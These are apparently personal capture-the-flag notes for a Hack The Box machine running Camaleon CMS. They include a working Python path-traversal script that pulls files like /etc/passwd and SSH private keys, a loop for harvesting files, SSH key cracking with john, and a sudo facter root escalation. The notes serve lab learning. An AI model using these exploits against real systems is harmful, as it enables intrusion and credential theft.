---
tags:
---
# Enumeration

| Property              | Value |
| --------------------- | ----- |
| IP                    |       |
| OS family             |       |
| Ports                 |       |
| Domain                |       |
| Hostname              |       |
| Web server            |       |
| Web server language   |       |
| Web server frameworks |       |

## Foothold
Initial enumeration
- Interesting services: 22,80,54321
- Cred brute-forcing services: ssh

http
- Forgot password func -> can test for emails but didn't find any
- Can create account and log into the admin panel
	- Admin panel is Camaleon CMS 2.9.0
	- Might be able to modify other users' passwords if we can find an email corresponding to a user with higher privileges
		- Pretty much confirmed here: https://github.com/advisories/GHSA-rp28-mvq3-wf8j
			- -> the vulnerability actually says you can use any parameters for the call to updated_ajax -> our user ID is 5, so we could try other user IDs -> make request in Burp for users 1-4 in the URL for /admin/users/userIdHere/updated_ajax -> didn't work, should try updating my own user's role to admin
			- -> according to [the commit fixing the vuln](https://github.com/owen2345/camaleon-cms/commit/179fd6b1ecf258d3e214aebfa87ac4a322ea4db4) we can send `password[string]` for any string while it should've just ben `password[password]` and `password[password_confirmation]` -> so `password` is just the sent form's name or something and we can just edit any element of it
- LFI exploit exists as well for 2.8.0: https://github.com/owen2345/camaleon-cms/security/advisories/GHSA-cp65-5m9r-vc2c and https://github.com/advisories/GHSA-cp65-5m9r-vc2c -> seems like it should be fixed but it isn't

54321
- Redirect to port 9001, but that's not reachable

Commands
```bash
nmapy $ip

# LFI exploitation
./lfi.py /etc/passwd
genlfi linux trivia william root | tail -n 40 > lfi_mini.txt
for p in $(cat lfi_mini.txt ); do echo "====== $p ======="; ./lfi.py "$p"; done > lfi.out  # Finds user.txt for william and an ed25519 private SSH key for trivia

# Crack SSH key
ssh2john trivia_id_25519 > trivia_ssh_key_hash
john --wordlist=$ROCKYOU trivia_ssh_key_hash --fork=2  # dragonballz
ssh -i trivia_id_25519 trivia@$ip
```

LFI exploit made with the help of the Burp Suite Python extension
```python
#!/usr/bin/env python3
import requests
import sys

session = requests.session()

burp0_url = f"http://facts.htb:80/admin/media/download_private_file?file=../../../../../..{sys.argv[1]}"
burp0_cookies = {"_factsapp_session": "DWoLqOS%2FauR2pUuAnACcIdatq3WyNwg3KEBMQp6%2F6bMnLuxbGuEPq3RYu2rrh14F5ACoTXWEzEG2Xm%2BEIExrSRNkAig651TfbJF21co%2FekQU72mN5sQuo1DqcvGoWRm3uaELD2Svvgeq0n5vimpPzOnT%2FgcDpsRsSoI2jAqcHkElHNMMN%2Fageq3lwx570PKJjxf7wbW2cxfSN55CS9otP0JWQ%2FCNeMoH4eRlWmwo8az%2B6NkmsNNVrOuwm4jDT%2BYBinPJXRLggo1PF6BMAK%2FQoaGsW9rqhSQ1PmMDK1HlGrp6cQA6m65DbaWB9T1PmuvmMxiyGLSUXyQv91XwoZvuceZpV3j7qXT4g%2FNhJeGNVI68z5uljO1xpliu5tGneJWG8hhdgLGgnEz%2BDkl8EA%3D%3D--ZyNmwLfB47q3F8AA--t5WQz3VhgbwjIa%2BOaXM0uA%3D%3D", "auth_token": "kNM-KRLriIe6lQP9KpUBQA%26Mozilla%2F5.0+%28X11%3B+Linux+x86_64%3B+rv%3A140.0%29+Gecko%2F20100101+Firefox%2F140.0%2610.10.15.142"}
burp0_headers = {"User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0", "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8", "Accept-Language": "en-US,en;q=0.5", "Accept-Encoding": "gzip, deflate, br", "Connection": "keep-alive", "Upgrade-Insecure-Requests": "1", "Priority": "u=0, i"}
r = session.get(burp0_url, headers=burp0_headers, cookies=burp0_cookies)

if r.status_code == 200:
    print(r.text)                                                                  
```

Reverse shell and user flag screenshot
## Privilege escalation

| Property       | Value |
| -------------- | ----- |
| Internal ports |       |
| Processes      |       |
| Architecture   |       |
| OS name        |       |
| Kernel version |       |
| Mounts         |       |
| Hostname       |       |
| Webapp home    |       |

Local as `trivia`
- Placeholder

Commands (local)
```bash
whoami

sudo -l  # (ALL) NOPASSWD: /usr/bin/facter
sudo facter --custom-dir=/home/trivia  # from GTFOBins
```

Commands (remote)
```bash
```

Shell and IP address + root/system flag screenshot

# Exploitation commands
```bash
```

# Flags

| user.txt |     |
| -------- | --- |
| root.txt |     |
# Lessons learned
